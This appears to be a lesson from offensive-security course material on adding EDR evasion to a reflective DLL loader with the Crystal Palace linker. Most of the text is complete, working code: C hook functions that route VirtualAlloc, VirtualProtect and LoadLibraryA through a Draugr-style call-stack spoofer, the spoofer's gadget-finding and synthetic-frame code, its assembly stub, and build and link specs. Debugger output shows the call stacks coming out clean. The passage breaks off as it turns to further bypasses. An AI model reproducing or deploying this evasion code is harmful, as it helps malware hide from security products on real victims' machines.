# Applying Evasive Tradecraft

Crystal Palace has a somewhat unique approach for applying tradecraft to a loader (and the capabilities that it's loading), which is by weaving tradecraft into the final output at link-time, rather than at build time.  This means that the loader itself can be written with 'vanilla' API calls, such as VirtualAlloc and VirtualProtect, and any evasive tradecraft required by the user can be applied at link-time.  The advantage of doing it this way is that it allows you to easily replace tradecraft without having to completely re-write your loader each time.

## Call stacks

Because our loader will (probably) run from unbacked memory (i.e. it won't be injected using a technique like [module stomping](https://www.ired.team/offensive-security/code-injection-process-injection/modulestomping-dll-hollowing-shellcode-injection)), all the API calls that it makes will result in garbage call stacks like this:

```
 # Child-SP          RetAddr               Call Site
00 00000071`73fff7f8 00000184`8ed00070     KERNELBASE!VirtualAlloc
01 00000071`73fff800 00000071`73fff830     0x00000184`8ed00070
02 00000071`73fff808 00000071`73fff830     0x00000071`73fff830
03 00000071`73fff810 00000000`0000000a     0x00000071`73fff830
04 00000071`73fff818 00000000`0000000d     0xa
05 00000071`73fff820 00000071`73fff8e0     0xd
06 00000071`73fff828 00007ffa`7b071734     0x00000071`73fff8e0
```

Any security product that uses ETW-TI to analyse call stacks will detect our loader fairly quickly, so let's apply some tradecraft that will allow us to get clean call stacks on these API calls.

In this lesson, we're going to implement call stack spoofing based on [Draugr](https://github.com/NtDallas/Draugr), but there are two parts that we need to consider.  The first is the call stack spoofing code itself, and the second is how we redirect API calls from the loader to use the stack spoofing code.

Let's start with the hooks...

### Hooks

The API calls that we care about the most in the loader are VirtualAlloc & VirtualProtect (for loading the DLL into memory), and LoadLibraryA (for resolving the DLLs imports).  These are the APIs that we want to push through the call stack spoofing proxy.

The hook functions can be defined in a separate COFF, like this:

```c
#include <windows.h>

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc   ( LPVOID, SIZE_T, DWORD, DWORD );
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$VirtualProtect ( LPVOID, SIZE_T, DWORD, PDWORD );

LPVOID WINAPI _VirtualAlloc ( LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD  flProtect )
{
    // TODO
}

BOOL WINAPI _VirtualProtect ( LPVOID lpAddress, SIZE_T dwSize, DWORD flNewProtect, PDWORD lpflOldProtect )
{
    // TODO
}

HMODULE WINAPI _LoadLibraryA ( LPCSTR lpLibFileName )
{
    // TODO
}
```

hooks.c

> [!INFO] Info
> When hooking, the target API functions need to have the same function prototype as the original so that arguments are handled correctly.  They are also decorated with the `WINAPI` attribute, which is short for `__attribute__((__stdcall__))`.  This ensures the compiler uses the proper ABI calling convention requirements, as most user mode APIs use the [stdcall](https://learn.microsoft.com/en-us/cpp/cpp/stdcall?view=msvc-170) calling convention.

Crystal Palace has a command called `attach` that will hook the specified DFR references in the loader, and redirect them to another function.  To use it in a spec file, we'll merge the hooks COFF into the loader and then attach the DFR references to the functions within that COFF.

```bash
x64:
    load "bin/loader.x64.o"
        make pic +gofirst

    ...

    load "bin/hooks.x64.o"  # read the hooks COFF
        merge               # merge into the loader PIC

    # hook the required APIs
    attach "KERNEL32$VirtualAlloc"   "_VirtualAlloc"
    attach "KERNEL32$VirtualProtect" "_VirtualProtect"
    attach "KERNEL32$LoadLibraryA"   "_LoadLibraryA"

    export
```

loader.spec

The loader COFF will reference the DFR functions, as expected:

```
000000000000005B 488B0500000000   mov    __imp_KERNEL32$VirtualAlloc,%rax
0000000000000062 FFD0             call   *%rax
```

However, these are replaced in the final PIC with calls to the hook functions:

```
00000000000000A3 E802130000   call   _VirtualAlloc
```

The next step is to perform the spoofed API calls inside each of these hook functions.  To facilitate this, we can expose a _spoof_call_ function.

```c
typedef struct {
    PVOID     function;
    int       argc;
    ULONG_PTR args [ 10 ];
} FUNCTION_CALL;

ULONG_PTR spoof_call ( FUNCTION_CALL * call );
```

spoof.h

The code in the hook functions can then be populate like so:

```c
#include <windows.h>
#include "spoof.h"

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc   ( LPVOID, SIZE_T, DWORD, DWORD );
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$VirtualProtect ( LPVOID, SIZE_T, DWORD, PDWORD );

LPVOID WINAPI _VirtualAlloc ( LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD  flProtect )
{
    FUNCTION_CALL call = { 0 };

    call.function = ( PVOID ) ( KERNEL32$VirtualAlloc );
    call.argc     = 4;

    call.args [ 0 ] = ( ULONG_PTR ) ( lpAddress );
    call.args [ 1 ] = ( ULONG_PTR ) ( dwSize );
    call.args [ 2 ] = ( ULONG_PTR ) ( flAllocationType );
    call.args [ 3 ] = ( ULONG_PTR ) ( flProtect );

    return ( LPVOID ) spoof_call ( &call );
}

BOOL WINAPI _VirtualProtect ( LPVOID lpAddress, SIZE_T dwSize, DWORD flNewProtect, PDWORD lpflOldProtect )
{
    FUNCTION_CALL call = { 0 };

    call.function = ( PVOID ) ( KERNEL32$VirtualProtect );
    call.argc     = 4;

    call.args [ 0 ] = ( ULONG_PTR ) ( lpAddress );
    call.args [ 1 ] = ( ULONG_PTR ) ( dwSize );
    call.args [ 2 ] = ( ULONG_PTR ) ( flNewProtect );
    call.args [ 3 ] = ( ULONG_PTR ) ( lpflOldProtect );

    return ( BOOL ) spoof_call ( &call );
}

HMODULE WINAPI _LoadLibraryA ( LPCSTR lpLibFileName )
{
    FUNCTION_CALL call = { 0 };

    call.function = ( PVOID ) ( LoadLibraryA );
    call.argc     = 1;

    call.args [ 0 ] = ( ULONG_PTR ) ( lpLibFileName );

    return ( HMODULE ) spoof_call ( &call );
}
```

The hook functions don't know (or care) about the specific implementation of the call stack spoofing technique.  It's viable for us to have multiple in our back pocket and just choose one at link-time (by merging the desired COFF file), as long as the same contract is fulfilled.  This is the flexibility offered by modular tradecraft.

### Spoof

Now let's get onto the spoofing.  These functions provide everything we need for crafting the fake stack frames, finding a suitable gadget frame, and pushing the call through an assembly stub (yet to be written).

```c
#include <windows.h>
#include "tcg.h"
#include "spoof.h"

DECLSPEC_IMPORT HMODULE           WINAPI KERNEL32$GetModuleHandleA       ( LPCSTR );
DECLSPEC_IMPORT PRUNTIME_FUNCTION WINAPI KERNEL32$RtlLookupFunctionEntry ( DWORD64, PDWORD64, PUNWIND_HISTORY_TABLE );
DECLSPEC_IMPORT ULONG             NTAPI  NTDLL$RtlRandomEx               ( PULONG );

#define RBP_OP_INFO 0x5
#define TEXT_HASH   0xEBC2F9B4

#define draugr_arg(i) ( ULONG_PTR ) call->args [ i ]

typedef struct {
    LPCWSTR   DllPath;
    ULONG     Offset;
    ULONGLONG TotalStackSize;
    BOOL      RequiresLoadLibrary;
    BOOL      SetsFramePointer;
    PVOID     ReturnAddress;
    BOOL      PushRbp;
    ULONG     CountOfCodes;
    BOOL      PushRbpIndex;
} STACK_FRAME;

typedef enum {
    UWOP_PUSH_NONVOL = 0,
    UWOP_ALLOC_LARGE,
    UWOP_ALLOC_SMALL,
    UWOP_SET_FPREG,
    UWOP_SAVE_NONVOL,
    UWOP_SAVE_NONVOL_FAR,
    UWOP_SAVE_XMM128 = 8,
    UWOP_SAVE_XMM128_FAR,
    UWOP_PUSH_MACHFRAME
} UNWIND_CODE_OPS;

typedef unsigned char UBYTE;

typedef union {
    struct {
        UBYTE CodeOffset;
        UBYTE UnwindOp : 4;
        UBYTE OpInfo   : 4;
    };
    USHORT FrameOffset;
} UNWIND_CODE;

typedef struct {
    UBYTE Version : 3;
    UBYTE Flags   : 5;
    UBYTE SizeOfProlog;
    UBYTE CountOfCodes;
    UBYTE FrameRegister : 4;
    UBYTE FrameOffset   : 4;
    UNWIND_CODE UnwindCode [ 1 ];
} UNWIND_INFO;

typedef struct {
    PVOID ModuleAddress;
    PVOID FunctionAddress;
    DWORD Offset;
} FRAME_INFO;

typedef struct {
    FRAME_INFO BaseThreadInitThunk;
    FRAME_INFO RtlUserThreadStart;
    PVOID      Gadget;
} SYNTHETIC_STACK_FRAME;

typedef struct {
    FUNCTION_CALL * FunctionCall;
    PVOID           StackFrame;
    PVOID           SpoofCall;
} DRAUGR_FUNCTION_CALL;

typedef struct {
    PVOID Fixup;
    PVOID OriginalReturnAddress;
    PVOID Rbx;
    PVOID Rdi;
    PVOID BaseThreadInitThunkStackSize;
    PVOID BaseThreadInitThunkReturnAddress;
    PVOID TrampolineStackSize;
    PVOID RtlUserThreadStartStackSize;
    PVOID RtlUserThreadStartReturnAddress;
    PVOID Ssn;
    PVOID Trampoline;
    PVOID Rsi;
    PVOID R12;
    PVOID R13;
    PVOID R14;
    PVOID R15;
} DRAUGR_PARAMETERS;

/**
 * Get information needed to craft the fake stack frames.
 * Uses Kernel32!BaseThreadInitThunk+0x17, ntdll!RtlUserThreadStart+02c
 * and a gadget from KernelBase.dll by default.
 */
void init_frame_info ( SYNTHETIC_STACK_FRAME * frame )
{
    PVOID kernel32 = KERNEL32$GetModuleHandleA ( "kernel32.dll" );
    PVOID ntdll    = KERNEL32$GetModuleHandleA ( "ntdll.dll" );

    frame->BaseThreadInitThunk.ModuleAddress   = kernel32;
    frame->BaseThreadInitThunk.FunctionAddress = ( PVOID ) GetProcAddress ( ( HMODULE ) kernel32, "BaseThreadInitThunk" );
    frame->BaseThreadInitThunk.Offset          = 0x17;

    frame->RtlUserThreadStart.ModuleAddress   = ntdll;
    frame->RtlUserThreadStart.FunctionAddress = ( PVOID ) GetProcAddress ( ( HMODULE ) ntdll, "RtlUserThreadStart" );
    frame->RtlUserThreadStart.Offset          = 0x2c;

    frame->Gadget = KERNEL32$GetModuleHandleA ( "KernelBase.dll" );
}

/**
 * Get the size of a module's .text section
 */
BOOL get_text_section_size ( PVOID module, PDWORD virtual_addr, PDWORD size )
{
    IMAGE_DOS_HEADER * dos_header = ( IMAGE_DOS_HEADER * ) ( module );

    if ( dos_header->e_magic != IMAGE_DOS_SIGNATURE ) {
        return FALSE;
    }

    IMAGE_NT_HEADERS * nt_headers = ( IMAGE_NT_HEADERS * ) ( ( UINT_PTR ) module + dos_header->e_lfanew );

    if ( nt_headers->Signature != IMAGE_NT_SIGNATURE ) {
        return FALSE;
    }

    IMAGE_SECTION_HEADER * section_header = IMAGE_FIRST_SECTION ( nt_headers );

    for ( int i = 0; i < nt_headers->FileHeader.NumberOfSections; i++ )
    {
        DWORD h = ror13hash ( ( char * ) section_header[ i ].Name );

        if ( h == TEXT_HASH )
        {
            * virtual_addr = section_header[ i ].VirtualAddress;
            * size         = section_header[ i ].SizeOfRawData;

            return TRUE;
        }
    }

    return FALSE;
}

/**
 * Calculate the required stack frame size of
 * a function based on its unwind information.
 */
PVOID calculate_function_stack_size( RUNTIME_FUNCTION * runtime_function, const DWORD64 image_base )
{
    UNWIND_INFO * unwind_info = NULL;
    ULONG unwind_operation    = 0;
    ULONG operation_info      = 0;
    ULONG index               = 0;
    ULONG frame_offset        = 0;

    STACK_FRAME stack_frame = { 0 };

    if ( ! runtime_function ) {
        return NULL;
    }

    unwind_info = ( UNWIND_INFO * ) ( runtime_function->UnwindData + image_base );

    while ( index < unwind_info->CountOfCodes )
    {
        unwind_operation = unwind_info->UnwindCode[ index ].UnwindOp;
        operation_info   = unwind_info->UnwindCode[ index ].OpInfo;

        /* don't use switch as it produces jump tables */
        if ( unwind_operation == UWOP_PUSH_NONVOL )
        {
            stack_frame.TotalStackSize += 8;

            if ( RBP_OP_INFO == operation_info )
            {
                stack_frame.PushRbp      = TRUE;
                stack_frame.CountOfCodes = unwind_info->CountOfCodes;
                stack_frame.PushRbpIndex = index + 1;
            }
        }
        else if ( unwind_operation == UWOP_SAVE_NONVOL )
        {
            index += 1;
        }
        else if ( unwind_operation == UWOP_ALLOC_SMALL )
        {
            stack_frame.TotalStackSize += ( ( operation_info * 8 ) + 8 );
        }
        else if ( unwind_operation == UWOP_ALLOC_LARGE )
        {
            index += 1;
            frame_offset = unwind_info->UnwindCode[ index ].FrameOffset;

            if ( operation_info == 0 )
            {
                frame_offset *= 8;
            }
            else
            {
                index += 1;
                frame_offset += ( unwind_info->UnwindCode[ index ].FrameOffset << 16 );
            }

            stack_frame.TotalStackSize += frame_offset;
        }
        else if ( unwind_operation == UWOP_SET_FPREG )
        {
            stack_frame.SetsFramePointer = TRUE;
        }
        else if ( unwind_operation == UWOP_SAVE_XMM128 )
        {
            return NULL;
        }

        index += 1;
    }

    if ( ( unwind_info->Flags & UNW_FLAG_CHAININFO ) != 0 )
    {
        index = unwind_info->CountOfCodes;

        if ( 0 != ( index & 1 ) ) {
            index += 1;
        }

        runtime_function = ( RUNTIME_FUNCTION * ) ( &unwind_info->UnwindCode[ index ] );
        return calculate_function_stack_size ( runtime_function, image_base );
    }

    stack_frame.TotalStackSize += 8;
    return ( PVOID ) ( stack_frame.TotalStackSize );
}

PVOID calculate_function_stack_size_wrapper ( PVOID return_address )
{
    RUNTIME_FUNCTION     * runtime_function = NULL;
    DWORD64                image_base       = 0;
    UNWIND_HISTORY_TABLE * history_table    = NULL;

    if ( ! return_address ) {
        return NULL;
    }

    runtime_function = KERNEL32$RtlLookupFunctionEntry ( ( DWORD64 ) return_address, &image_base, history_table );

    if ( runtime_function == NULL ) {
        return NULL;
    }

    return calculate_function_stack_size ( runtime_function, image_base );
}

/**
 * Find a suitable jmp QWORD PTR [rbx]
 * gadget in the given module
 */
PVOID find_gadget ( PVOID module )
{
    BOOL found_gadgets      = FALSE;
    DWORD text_section_size = 0;
    DWORD text_section_va   = 0;
    DWORD counter           = 0;
    ULONG seed              = 0;
    ULONG random_num        = 0;
    PVOID mod_text_section  = NULL;

    PVOID gadget_list [ 15 ] = { 0 };

    if ( ! found_gadgets )
    {
        if ( ! get_text_section_size ( module, &text_section_va, &text_section_size ) ) {
            return NULL;
        }

        mod_text_section = ( PBYTE ) ( ( UINT_PTR ) module + text_section_va );

        for ( int i = 0; i < ( text_section_size - 2 ); i++ )
        {
            /* x64 opcodes are ff 23 */
            if ( ( ( PBYTE ) mod_text_section ) [ i ] == 0xFF && ( ( PBYTE ) mod_text_section ) [ i + 1 ] == 0x23 )
            {
                gadget_list [ counter ] = ( PVOID ) ( ( UINT_PTR ) mod_text_section + i );
                counter++;

                if ( counter == 15 ) {
                    break;
                }
            }
        }

        found_gadgets = TRUE;
    }

    seed       = 0x1337;
    random_num = NTDLL$RtlRandomEx ( &seed );
    random_num %= counter;

    return gadget_list [ random_num ];
}

/* implemented in draugr.asm */
extern PVOID draugr_stub ( );

ULONG_PTR draugr_wrapper ( PVOID function_ptr, PVOID arg1, PVOID arg2, PVOID arg3, PVOID arg4, PVOID arg5, PVOID arg6, PVOID arg7, PVOID arg8, PVOID arg9, PVOID arg10, PVOID arg11, PVOID arg12 )
{
    int attempts         = 0;
    PVOID return_address = NULL;

    /*
     * get information required to
     * craft the fake stack frames
     */
    SYNTHETIC_STACK_FRAME frame = { 0 };
    init_frame_info ( &frame );

    DRAUGR_PARAMETERS draugr_params = { 0 };

    /*
     * calculate the return address of the fake BaseThreadInitThunk
     * stack frame and the correct stack frame size
     */
    return_address                                 = ( PVOID ) ( ( UINT_PTR ) frame.BaseThreadInitThunk.FunctionAddress + frame.BaseThreadInitThunk.Offset );
    draugr_params.BaseThreadInitThunkStackSize     = calculate_function_stack_size_wrapper ( return_address );
    draugr_params.BaseThreadInitThunkReturnAddress = return_address;

    if ( ! draugr_params.BaseThreadInitThunkStackSize || ! draugr_params.BaseThreadInitThunkReturnAddress ) {
        return ( ULONG_PTR ) ( NULL );
    }

    /*
     * calculate the return address of the fake RtlUserThreadStart
     * stack frame and the correct stack frame size
     */
    return_address                                = ( PVOID ) ( (UINT_PTR ) frame.RtlUserThreadStart.FunctionAddress + frame.RtlUserThreadStart.Offset );
    draugr_params.RtlUserThreadStartStackSize     = calculate_function_stack_size_wrapper ( return_address );
    draugr_params.RtlUserThreadStartReturnAddress = return_address;

    if ( ! draugr_params.RtlUserThreadStartStackSize || ! draugr_params.RtlUserThreadStartReturnAddress ) {
        return (ULONG_PTR)(NULL);
    }

    /*
     * try to find a suitable gadget frame.
     * we abort after 15 tries.
     */
    do
    {
        draugr_params.Trampoline          = find_gadget ( frame.Gadget );
        draugr_params.TrampolineStackSize = calculate_function_stack_size_wrapper ( draugr_params.Trampoline );

        attempts++;

        if ( attempts > 15 ) {
            return ( ULONG_PTR ) ( NULL );
        }
                                                              /* 0x80 is the minimum safe stack size for 10 args */
    } while ( draugr_params.TrampolineStackSize == NULL || ( ( __int64 ) draugr_params.TrampolineStackSize < 0x80 ) );

    if ( ! draugr_params.Trampoline || ! draugr_params.TrampolineStackSize ) {
        return ( ULONG_PTR ) ( NULL );
    }

    /* make the call */
    return ( ULONG_PTR ) draugr_stub ( arg1, arg2, arg3, arg4, &draugr_params, function_ptr, 8, arg5, arg6, arg7, arg8, arg9, arg10, arg11, arg12 );
}

/**
 * Stack spoof an API call via Draugr
 */
ULONG_PTR spoof_call ( FUNCTION_CALL * call )
{
    if ( call->argc == 0 ) {
        return draugr_wrapper ( call->function, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL );
    } else if ( call->argc == 1 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 2 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 3 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 4 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 5 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 6 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), NULL, NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 7 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), NULL, NULL, NULL, NULL, NULL);
    } else if ( call->argc == 8 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), ( PVOID ) draugr_arg ( 7 ), NULL, NULL, NULL, NULL);
    } else if ( call->argc == 9 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), ( PVOID ) draugr_arg ( 7 ), ( PVOID ) draugr_arg ( 8 ), NULL, NULL, NULL);
    } else if ( call->argc == 10 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), ( PVOID ) draugr_arg ( 7 ), ( PVOID ) draugr_arg ( 8 ), ( PVOID ) draugr_arg ( 9 ), NULL, NULL);
    } else if ( call->argc == 11 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), ( PVOID ) draugr_arg ( 7 ), ( PVOID ) draugr_arg ( 8 ), ( PVOID ) draugr_arg ( 9 ), ( PVOID ) draugr_arg ( 10 ), NULL);
    } else if ( call->argc == 12 ) {
        return draugr_wrapper ( call->function, ( PVOID ) draugr_arg ( 0 ), ( PVOID ) draugr_arg ( 1 ), ( PVOID ) draugr_arg ( 2 ), ( PVOID ) draugr_arg ( 3 ), ( PVOID ) draugr_arg ( 4 ), ( PVOID ) draugr_arg ( 5 ), ( PVOID ) draugr_arg ( 6 ), ( PVOID ) draugr_arg ( 7 ), ( PVOID ) draugr_arg ( 8 ), ( PVOID ) draugr_arg ( 9 ), ( PVOID ) draugr_arg ( 10 ), ( PVOID ) draugr_arg ( 11 ) );
    } else {
        return ( ULONG_PTR ) ( NULL );
    }
}
```

spoof.c

The assembly code for producing the fake stack frames is as follows:

```asm
[BITS 64]

    draugr_stub:
        pop rax                  ; Real return address in rax

        mov r10, rdi             ; Store OG rdi in r10
        mov r11, rsi             ; Store OG rsi in r11

        mov rdi, [ rsp + 32 ]    ; Storing struct in rdi
        mov rsi, [ rsp + 40 ]    ; Storing function to call

        ; ---------------------------------------------------------------------
        ; Storing our original registers
        ; ---------------------------------------------------------------------

        mov [ rdi + 24 ], r10     ; Storing OG rdi into param
        mov [ rdi + 88 ], r11     ; Storing OG rsi into param
        mov [ rdi + 96 ], r12     ; Storing OG r12 into param
        mov [ rdi + 104 ], r13    ; Storing OG r13 into param
        mov [ rdi + 112 ], r14    ; Storing OG r14 into param
        mov [ rdi + 120 ], r15    ; Storing OG r15 into param

        mov r12, rax              ; OG code used r12 for ret addr

        ; ---------------------------------------------------------------------
        ; Prepping to move stack args
        ; ---------------------------------------------------------------------

        xor r11, r11               ; r11 will hold the # of args that have been "pushed"
        mov r13, [ rsp + 0x30 ]    ; r13 will hold the # of args total that will be pushed

        mov r14, 0x200             ; r14 will hold the offset we need to push stuff
        add r14, 8
        add r14, [ rdi + 56 ]      ; stack size of RUTS
        add r14, [ rdi + 48 ]      ; stack size of BTIT
        add r14, [ rdi + 32 ]      ; stack size of our gadget frame
        sub r14, 0x20              ; first stack arg is located at +0x28 from rsp, so we sub 0x20 from the offset. Loop will sub 0x8 each time

        mov r10, rsp
        add r10, 0x30              ; offset of stack arg added to rsp

        looping:
            xor r15, r15      ; r15 will hold the offset + rsp base
            cmp r11d, r13d    ; comparing # of stack args added vs # of stack args we need to add
            je finish

            ; ---------------------------------------------------------------------
            ; Getting location to move the stack arg to
            ; ---------------------------------------------------------------------

            sub r14, 8      ; 1 arg means r11 is 0, r14 already 0x28 offset.
            mov r15, rsp    ; get current stack base
            sub r15, r14    ; subtract offset

            ; ---------------------------------------------------------------------
            ; Procuring the stack arg
            ; ---------------------------------------------------------------------

            add r10, 8

            push qword [ r10 ]
            pop qword [ r15 ]

            ; ---------------------------------------------------------------------
            ; Increment the counter and loop back in case we need more args
            ; ---------------------------------------------------------------------
            add r11, 1
            jmp looping

        finish:

        ; ----------------------------------------------------------------------
        ; Creating a big 320 byte working space
        ; ----------------------------------------------------------------------

        sub rsp, 0x200

        ; ----------------------------------------------------------------------
        ; Pushing a 0 to cut off the return addresses after RtlUserThreadStart.
        ; Need to figure out why this cuts off the call stack
        ; ----------------------------------------------------------------------

        push 0

        ; ----------------------------------------------------------------------
        ; RtlUserThreadStart frame
        ; ----------------------------------------------------------------------

        sub rsp, [ rdi + 56 ]
        mov r11, [ rdi + 64 ]
        mov [ rsp ], r11

        ; ----------------------------------------------------------------------
        ; BaseThreadInitThunk frame
        ; ----------------------------------------------------------------------

        sub rsp, [ rdi + 32 ]
        mov r11, [ rdi + 40 ]
        mov [ rsp ], r11

        ; ----------------------------------------------------------------------
        ; Gadget frame
        ; ----------------------------------------------------------------------

        sub rsp, [ rdi + 48 ]
        mov r11, [ rdi + 80 ]
        mov [ rsp ], r11

        ; ----------------------------------------------------------------------
        ; Adjusting the param struct for the fixup
        ; ----------------------------------------------------------------------

        mov r11, rsi              ; Copying function to call into r11

        mov [ rdi + 8 ], r12      ; Real return address is now moved into the "OG_retaddr" member
        mov [ rdi + 16 ], rbx     ; original rbx is stored into "rbx" member
        lea rbx, [ rel fixup ]    ; Fixup address is moved into rbx
        mov [ rdi ], rbx          ; Fixup member now holds the address of Fixup
        mov rbx, rdi              ; Address of param struct (Fixup) is moved into rbx

        ; ----------------------------------------------------------------------
        ; Syscall stuff. Shouldn't affect performance even if a syscall isnt made
        ; ----------------------------------------------------------------------
        mov r10, rcx
        mov rax, [ rdi + 72 ]

        jmp r11

        fixup:
            mov rcx, rbx
            add rsp, 0x200           ; Big frame thing
            add rsp, [ rbx + 48 ]    ; Stack size
            add rsp, [ rbx + 32 ]    ; Stack size
            add rsp, [ rbx + 56 ]    ; Stack size

            mov rbx, [ rcx + 16 ]     ; Restoring OG RBX
            mov rdi, [ rcx + 24 ]     ; ReStoring OG rdi
            mov rsi, [ rcx + 88 ]     ; ReStoring OG rsi
            mov r12, [ rcx + 96 ]     ; ReStoring OG r12
            mov r13, [ rcx + 104 ]    ; ReStoring OG r13
            mov r14, [ rcx + 112 ]    ; ReStoring OG r14
            mov r15, [ rcx + 120 ]    ; ReStoring OG r15
            push rax

            xor rax, rax
            pop rax
            jmp QWORD [ rcx + 8 ]
```

draugr.asm

To build this via the Makefile, make sure you have nasm installed.

```bash
CC_64=x86_64-w64-mingw32-gcc
NASM=nasm

all: bin/loader.x64.o

bin:
	mkdir bin

bin/loader.x64.o: bin
	$(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/loader.c   -o bin/loader.x64.o
	$(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/services.c -o bin/services.x64.o
    $(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/hooks.c    -o bin/hooks.x64.o
    $(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/spoof.c    -o bin/spoof.x64.o
	$(NASM) src/draugr.asm -o bin/draugr.x64.bin

clean:
	rm -f bin/*
```

To bring all these pieces together in the spec file, we can do:

```bash
x64:
    load "bin/loader.x64.o"
        make pic +gofirst +optimize

    ...

    load "bin/hooks.x64.o"     # load and merge the hooks COFF
        merge

    load "bin/spoof.x64.o"     # load and merge the spoof COFF
        merge

    load "bin/draugr.x64.bin"  # load and link the assembly stub
        linkfunc "draugr_stub"

    # hook the APIs
    attach "KERNEL32$VirtualAlloc"   "_VirtualAlloc"
    attach "KERNEL32$VirtualProtect" "_VirtualProtect"
    attach "KERNEL32$LoadLibraryA"   "_LoadLibraryA"

    push $DLL
        link "dll"

    export
```

> [!INFO] Info
> The merge command only works when merging objects of the same type (e.g. COFFs with COFFs).  It cannot merge raw assembly with a COFF, which is why we use `linkfunc` here instead.  This merges the assembly into the .text section and links it to the specified symbol.

If we debug the final loader, we'll see the API calls being proxied as intended:

```
 # Child-SP          RetAddr               Call Site
00 000000b8`ff3fdf58 00007ffb`45057633     KERNELBASE!VirtualAlloc
01 000000b8`ff3fdf60 00007ffb`4774e8d7     KERNELBASE!GetSortNode+0x1a33
02 000000b8`ff3ff5a0 00007ffb`47d2c53c     KERNEL32!BaseThreadInitThunk+0x17
03 000000b8`ff3ff5d0 00000000`00000000     ntdll!RtlUserThreadStart+0x2c

 # Child-SP          RetAddr               Call Site
00 000000b8`ff3ff408 00007ffb`4515fa5a     KERNELBASE!LoadLibraryA
01 000000b8`ff3ff410 00007ffb`4774e8d7     KERNELBASE!GetConsoleAliasInternal+0xda
02 000000b8`ff3ff500 00007ffb`47d2c53c     KERNEL32!BaseThreadInitThunk+0x17
03 000000b8`ff3ff530 00000000`00000000     ntdll!RtlUserThreadStart+0x2c

 # Child-SP          RetAddr               Call Site
00 00000035`fd5ff2f8 00007ffb`4513db02     KERNELBASE!VirtualProtect
01 00000035`fd5ff300 00007ffb`4774e8d7     KERNELBASE!Internal_EnumSystemCodePages+0x52
02 00000035`fd5ff600 00007ffb`47d2c53c     KERNEL32!BaseThreadInitThunk+0x17
03 00000035`fd5ff630 00000000`00000000     ntdll!RtlUserThreadStart+0x2c
```

## Call me maybe

Even though we now have these awesome looking call stacks, they're still not good enough to bypass some EDRs.  Let's study the following call stack which shows a spoofed call to LoadLibraryA:

```
 # Child-SP          RetAddr               Call Site
00 00000000`00c7ea58 00007ffb`26d62ac6     ntdll!LdrLoadDll
01 00000000`00c7ea60 00007ffb`26e453dd     KERNELBASE!LoadLibraryExW+0xe6
02 00000000`00c7ead0 00007ffb`26eb3caa     KERNELBASE!LoadLibraryA+0x8d
03 0000006f`303feb10 00007ffa`7d18e8d7     KERNELBASE!GetConsoleAliasInternal+0xda
04 0000006f`303fec00 00007ffa`7d2bc34c     KERNEL32!BaseThreadInitThunk+0x17
